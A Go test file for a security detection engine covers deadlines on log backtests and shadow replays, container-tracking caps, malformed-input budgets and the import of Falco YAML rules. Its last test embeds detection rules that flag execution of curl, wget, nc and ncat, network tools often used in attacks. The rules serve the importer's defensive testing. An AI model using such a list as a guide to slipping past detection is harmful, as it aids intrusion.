func TestLogStoreQueryDeadlineAndContainerCap(t *testing.T) {
	engine := mustCompile(t, Rule{ID: "log-root", Title: "log", Severity: models.SeverityHigh, Source: SourceLogs, Condition: Condition{Field: "actor", Op: OpEq, Value: "root"}})
	blocking := func() *scriptedLogStore {
		return &scriptedLogStore{queryFn: func(ctx context.Context, q models.LogQuery) (models.LogQueryResult, error) {
			if _, ok := ctx.Deadline(); !ok {
				t.Error("query context must have a deadline")
			}
			<-ctx.Done()
			return models.LogQueryResult{}, ctx.Err()
		}}
	}
	report, err := BacktestLogStore(context.Background(), engine, blocking(), "ws", BacktestOptions{MaxDuration: 50 * time.Millisecond})
	if err != nil {
		t.Fatalf("BacktestLogStore deadline must truncate cleanly: %v", err)
	}
	if !report.Truncated || report.TruncatedReason != "duration_limit" || report.Partial {
		t.Fatalf("backtest deadline report wrong: %+v", report)
	}

	imported, err := ImportFalcoYAML([]byte("- rule: Exec\n  desc: x\n  condition: evt.type = execve\n  output: x\n  priority: High\n"))
	if err != nil {
		t.Fatalf("falco import: %v", err)
	}
	shadow, err := ShadowReplayLogStore(context.Background(), imported.Rules, blocking(), "ws", ShadowReplayOptions{MaxDuration: 50 * time.Millisecond})
	if err != nil {
		t.Fatalf("ShadowReplayLogStore deadline must truncate cleanly: %v", err)
	}
	if !shadow.Truncated || shadow.TruncatedReason != "duration_limit" || shadow.Partial {
		t.Fatalf("shadow deadline report wrong: %+v", shadow)
	}

	state := newShadowState(mustCompile(t), ShadowReplayOptions{})
	h1 := state.hostFor("h1", "host1")
	for i := 0; i < maxTrackedContainers; i++ {
		state.recordContainer(h1, "c"+itoa(i))
	}
	if len(state.containers) != maxTrackedContainers {
		t.Fatalf("global container cap wrong: %d", len(state.containers))
	}
	h2 := state.hostFor("h2", "host2")
	state.recordContainer(h2, "overflow")
	if _, ok := state.containers["overflow"]; ok {
		t.Fatal("overflow container must not enter global set")
	}
	if _, ok := h2.containers["overflow"]; ok {
		t.Fatal("overflow container must not enter per-host set")
	}
	state.recordContainer(h2, "c0")
	if _, ok := h2.containers["c0"]; !ok {
		t.Fatal("already tracked container should be recorded for another host")
	}
}

func TestLogStorePaginationSharesAbsoluteDeadline(t *testing.T) {
	engine := mustCompile(t, Rule{ID: "log-root", Title: "log", Severity: models.SeverityHigh, Source: SourceLogs, Condition: Condition{Field: "actor", Op: OpEq, Value: "root"}})
	imported, err := ImportFalcoYAML([]byte("- rule: Exec\n  desc: x\n  condition: evt.type = execve\n  output: x\n  priority: High\n"))
	if err != nil {
		t.Fatalf("falco import: %v", err)
	}
	for _, tc := range []struct {
		name string
		call func(*scriptedLogStore) error
	}{
		{"backtest", func(s *scriptedLogStore) error {
			rep, err := BacktestLogStore(context.Background(), engine, s, "ws", BacktestOptions{MaxDuration: 30 * time.Millisecond})
			if err != nil {
				t.Fatalf("backtest deadline pagination: %v", err)
			}
			if !rep.Truncated || rep.TruncatedReason != "duration_limit" || rep.Partial {
				t.Fatalf("backtest page 2 deadline report wrong: %+v", rep)
			}
			return nil
		}},
		{"shadow", func(s *scriptedLogStore) error {
			rep, err := ShadowReplayLogStore(context.Background(), imported.Rules, s, "ws", ShadowReplayOptions{MaxDuration: 30 * time.Millisecond})
			if err != nil {
				t.Fatalf("shadow deadline pagination: %v", err)
			}
			if !rep.Truncated || rep.TruncatedReason != "duration_limit" || rep.Partial {
				t.Fatalf("shadow page 2 deadline report wrong: %+v", rep)
			}
			return nil
		}},
	} {
		t.Run(tc.name, func(t *testing.T) {
			page := 0
			var firstDeadline time.Time
			store := &scriptedLogStore{queryFn: func(ctx context.Context, q models.LogQuery) (models.LogQueryResult, error) {
				page++
				deadline, ok := ctx.Deadline()
				if !ok {
					t.Fatal("query context must have a deadline")
				}
				if page == 1 {
					firstDeadline = deadline
					return models.LogQueryResult{NextCursor: "page2"}, nil
				}
				if !deadline.Equal(firstDeadline) {
					t.Fatalf("page 2 deadline changed: page1=%v page2=%v", firstDeadline, deadline)
				}
				<-ctx.Done()
				return models.LogQueryResult{}, ctx.Err()
			}}
			if err := tc.call(store); err != nil {
				t.Fatal(err)
			}
			if page != 2 {
				t.Fatalf("expected 2 pages, got %d", page)
			}
		})
	}
}

func TestMalformedJSONLChargesRawWhitespaceBytes(t *testing.T) {
	engine := mustCompile(t, Rule{ID: "log-root", Title: "log", Severity: models.SeverityHigh, Source: SourceLogs, Condition: Condition{Field: "actor", Op: OpEq, Value: "root"}})
	imported, err := ImportFalcoYAML([]byte("- rule: Exec\n  desc: x\n  condition: evt.type = execve\n  output: x\n  priority: High\n"))
	if err != nil {
		t.Fatalf("falco import: %v", err)
	}
	padded := strings.Repeat(" ", 16) + "{bad}\n"
	rep, err := BacktestJSONL(context.Background(), engine, strings.NewReader(padded), BacktestOptions{MaxMalformedBytes: 8, MaxParseErrors: 100})
	if err != nil {
		t.Fatalf("BacktestJSONL malformed raw bytes: %v", err)
	}
	if !rep.Truncated || rep.TruncatedReason != "malformed_input_limit" || rep.ParseErrors != 1 {
		t.Fatalf("backtest malformed raw byte budget wrong: %+v", rep)
	}
	shadow, err := ShadowReplayJSONL(context.Background(), imported.Rules, strings.NewReader(padded), ShadowReplayOptions{MaxMalformedBytes: 8})
	if err != nil {
		t.Fatalf("ShadowReplayJSONL malformed raw bytes: %v", err)
	}
	if !shadow.Truncated || shadow.TruncatedReason != "malformed_input_limit" || shadow.ParseErrors != 1 {
		t.Fatalf("shadow malformed raw byte budget wrong: %+v", shadow)
	}
}

func TestFalcoAppendRejectsAdditionalMetadataFields(t *testing.T) {
	yamlDoc := `
- rule: Base Exec Rule
  desc: detect curl
  condition: evt.type = execve and proc.name = curl
  output: "curl executed"
  priority: WARNING
- rule: Base Exec Rule
  append: true
  condition: or proc.name = wget
  skip-if-unknown-filter: true
- rule: Base Exec Rule Two
  desc: detect nc
  condition: evt.type = execve and proc.name = nc
  output: "nc executed"
  priority: WARNING
- rule: Base Exec Rule Two
  append: true
  condition: or proc.name = ncat
  warn_evttypes: false
`
	res, err := ImportFalcoYAML([]byte(yamlDoc))
	if err != nil {
		t.Fatalf("ImportFalcoYAML: %v", err)
	}
	if len(res.Rules) != 0 {
		t.Fatalf("expected 0 imported rules when append carries extra metadata, got %d", len(res.Rules))
	}
	appendErrors := 0
	for _, d := range res.Diagnostics {
		if d.Code == "unsupported_falco_append" {
			appendErrors++
		}
	}
	if appendErrors < 2 {
		t.Fatalf("expected at least 2 unsupported_falco_append diagnostics, got %d (%+v)", appendErrors, res.Diagnostics)
	}
}
